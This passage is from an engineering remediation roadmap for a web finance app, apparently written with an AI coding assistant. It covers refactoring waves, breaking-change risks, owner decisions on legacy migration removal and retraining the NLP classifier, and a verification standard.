`UX-1` toast + inline validation replacing 13 `alert()`s · `UX-2` skeletons · `UX-3` error states · `UI-5` `UI-6` breakpoint unification · `UI-9` `UI-10` dark mode · `DATA-7` `DATA-8`.
**Breaking risk:** UI-5 unifies breakpoints — expect visual regressions across the 600–768 band; review on real devices.

### Wave 6 — Architecture · L–XL
`ARCH-1` modularise `app.js` · `ARCH-2` `ARCH-3` `ARCH-4` de-duplicate · `FRAG-1` guard listeners · `PERF-7` delegation + virtualization · `PERF-5` content hashing (removes the `no-store` need) · `SEC-7` `SEC-8` `SEC-9`.
**Breaking risk: high.** Do only with Wave 0 test coverage in place.

### Wave 7 — Polish · S–L
`COMPAT-1` · `NLP-1…5` · `DOC-1` · `UI-15` `UI-16` `UI-17` · `UX-4` · `MISC-1` `MISC-2` · `PERF-8` `PERF-9` · `OFF-1…4`.

---

## Potentially breaking changes

| Change | Risk |
|---|---|
| `AUTH-1` | Auth gate — a regression locks users out. Stage carefully. |
| `DATA-2` / `DATA-3` | Migration path — a regression duplicates or loses data. Fixture-test first. |
| `PERF-1` | If the lazy loader is itself broken, charts disappear. Verify before merging. |
| `UI-5` | Breakpoint unification will shift layout across 600–768px. |
| `ARCH-1` | Large-scale refactor of untested code. Gated on Wave 0. |
| `PERF-5` | Changing cache headers can serve stale assets if hashing is wrong. |

## Owner decisions — recorded 2026-12-19

### ✅ RESOLVED

**D1 · Brand colours (A11Y-3) — fix using the UI skills.**
Done via the `design-system` skill's three-layer architecture. Full spec: **[DESIGN_TOKENS.md](DESIGN_TOKENS.md)**. Hue and saturation preserved; only lightness shifts, by the minimum needed to clear AA against the worst-case surface. Current vivid hues stay as fills; darker `--*-text` variants added for text. Two judgment calls recorded there: the text scale had to be **rebuilt** (the naive `--text-3` fix collided with `--text-2`), and `--border` was **split** rather than blanket-raised, because WCAG 1.4.11 covers control boundaries, not decorative hairlines.

**D2 · Legacy migration is not needed — delete, do not fix.**
This **materially changes DATA-2 and DATA-3**: they are no longer "make the migration crash-safe" (M, risky) but "remove it" (S, low-risk). Revised scope:
- Delete `migrateLegacyData()` (`app.js:4481-4549`) and its call in `initAccounts` (`:4551`).
- Delete the three legacy blocks in `firestore.rules:44-56` — this also closes **SEC-7**'s "legacy paths writable" gap for free.
- `_once`'s missing `fromCache` guard (DATA-3) still matters for `initAccounts`, `renameAccount` and `_deleteAccount`, which all use it — so **LEAK-1 and the `_once` hardening remain in scope**, just no longer as a data-loss risk.
- Keep the `meta/accounts` marker write in `category-setup.js:400` or remove it with the rest — decide at implementation time; nothing reads `mainAccountId`.
- **Net effect:** two P0 items downgrade to P1/S, one P2 security gap closes, and the riskiest change in Wave 1 disappears.

**D3 · NLP — retrain.**
NLP-1/2/3 shift from patching to a clean retrain, which is the right call: the shipped model is 29 classes formed from the **union of two incompatible taxonomies** (RC-12), trained on 14,500 synthetic template rows, while the 132 real transactions contributed nothing. Retraining scope:
- One coherent taxonomy — resolve `Bills`/`Bills & Utilities`, `Travel`/`Transport`/`Ticket`, `Food & Dining`/`Meal`/`Breakfast`/`Snacks`/`Tea`/`Grocery`.
- Train on real labelled data; keep synthetic rows only as augmentation.
- **Persist a metrics artifact** this time — the "97%" claim is unverifiable precisely because `classification_report` only ever went to stdout.
- Fix tokenisation parity (NLP-2: `₹` is kept client-side but absent from the trained vocabulary) **before** training, or the mismatch is baked in again.
- Rebuild `SEMANTIC_GROUPS` to cover every class (currently 15 of 29).
- Fix amount parsing (NLP-1) independently — it is in `nlp.js`, not the model.
- Opportunity: a sparse vector + quantised binary model addresses **PERF-2** at the same time (3.3 MB → ~5–10× smaller [est.], and skips the mobile JSON.parse).
- `train_model.py:29` uses `multi_class="multinomial"`, removed in sklearn 1.7 — must be updated to retrain at all.

**D6 · ARCH-1 scope — XL, full modularisation.**
Proceed with full modularisation of `app.js` rather than targeted extraction. This is the highest-risk item in the roadmap against an untested 4897-line file, so it is **hard-gated on Wave 0** (DEV-1 + TEST-1). Suggested seams, in dependency order: `firebase-refs` → `escape/safe-html` → `color-picker` (shared with `category-setup.js`, kills ARCH-3) → `nlp-entry` (kills ARCH-4) → `renderers` → `overlays` (enables A11Y-5's shared controller) → `accounts`. Each seam should land and be verified independently; do not attempt a single cut-over.

### ⏳ STILL OPEN

**D4 · App Check + billing budget (SEC-6).** Console-only — I cannot do this from the repo. **This is the only finding with direct financial cost**, so it is worth doing regardless of the engineering waves.

**D5 · Browser floor (COMPAT-1).** Supporting iOS 15–16.3 costs ~3 regex rewrites in `nlp.js`. Currently the entire NLP feature is dead on those versions behind a misleading "please refresh" message that never resolves. Cheap to fix; needs a call on whether that install base matters to you.

---

## Verification standard

No item is complete until: the change is verified in a browser (there are no tests to rely on yet); the stated verification criterion passes; `CLAUDE.md` and the affected `docs/internal/` files are updated with **false statements removed, not just appended to**; and the decision is recorded in `CHANGE_HISTORY.md`.
